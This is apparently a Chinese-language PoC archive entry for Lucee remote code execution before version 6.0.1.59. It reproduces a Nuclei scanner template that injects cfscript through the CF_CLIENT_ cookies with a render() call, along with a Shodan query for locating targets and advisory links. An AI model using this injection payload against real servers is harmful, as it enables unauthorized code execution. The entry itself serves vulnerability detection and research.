---
title: 'lucee-rce: Lucee < 6.0.1.59 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Lucee
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/lucee-rce.yaml
biupoc_url: https://poc.biu.life/ti/KRMHL6ua0E5gR1Ag9jIMIzzWv5LPRStVvOK04E5jekROAQwl4MusGoHrkT_lhgqtJuJp9sMAqH5nw6SYuLqGCEij261xY2g-
references:
- https://www.tenable.com/plugins/was/115032
- https://docs.escape.tech/documentation/platform/vulnerabilities/lucee_rce/
- https://projectdiscovery.io/blog/hello-lucee-let-us-hack-apple-again
- https://www.petefreitag.com/blog/lucee-rce-vulnerabilities/
- https://github.com/cfwheels/cfwheels/discussions/1403
- https://vulncheck.com/advisories/lucee-admin-interface-rce
- https://github.com/lucee/Lucee/security/advisories/GHSA-vwjx-mmwm-pwrf
- https://s4e.io/tools/lucee-remote-code-execution
- https://www.hoyahaxa.com/2024/02/thinking-defensively-about-three-recent.html
- https://vulners.com/cnvd/CNVD-2024-15687
---

# lucee-rce: Lucee < 6.0.1.59 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KRMHL6ua0E5gR1Ag9jIMIzzWv5LPRStVvOK04E5jekROAQwl4MusGoHrkT_lhgqtJuJp9sMAqH5nw6SYuLqGCEij261xY2g-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Lucee
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: lucee-rce

info:
  name: Lucee < 6.0.1.59 - Remote Code Execution
  author: rootxharsh,iamnoooob,pdresearch
  severity: critical
  reference:
    - https://blog.projectdiscovery.io/hello-lucee-let-us-hack-apple-again
  classification:
    cwe-id: CWE-95
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"Lucee"
  tags: lucee,rce,oast,vuln

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
        Cookie: CF_CLIENT_=render('<cfscript>writeoutput(ToBinary("{{base64('{{randstr}}')}}"))</cfscript>'); CF_CLIENT_LUCEE=render('<cfscript>writeoutput(ToBinary("{{base64('{{randstr}}')}}"))</cfscript>');

    matchers:
      - type: dsl
        dsl:
          - contains(body, "{{randstr}}")
          - contains(header, "cfid")
          - contains(header, "cftoken")
        condition: and
# digest: 4b0a00483046022100fb670510f9abf10d0f38ba8a6d09b277a401c2036ac396070773cebb8ab52084022100aee4004fc3577273d9d3d1249c80fdbc4167c226235f06f0ba88921e51e84a56:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lucee-rce-lucee-6-0-1-59-remote-code-execution.yaml`](../../pocs/2025/2025_lucee-rce-lucee-6-0-1-59-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/lucee-rce.yaml
- https://www.tenable.com/plugins/was/115032
- https://docs.escape.tech/documentation/platform/vulnerabilities/lucee_rce/
- https://projectdiscovery.io/blog/hello-lucee-let-us-hack-apple-again
- https://www.petefreitag.com/blog/lucee-rce-vulnerabilities/
- https://github.com/cfwheels/cfwheels/discussions/1403
- https://vulncheck.com/advisories/lucee-admin-interface-rce
- https://github.com/lucee/Lucee/security/advisories/GHSA-vwjx-mmwm-pwrf
- https://s4e.io/tools/lucee-remote-code-execution
- https://www.hoyahaxa.com/2024/02/thinking-defensively-about-three-recent.html
- https://vulners.com/cnvd/CNVD-2024-15687
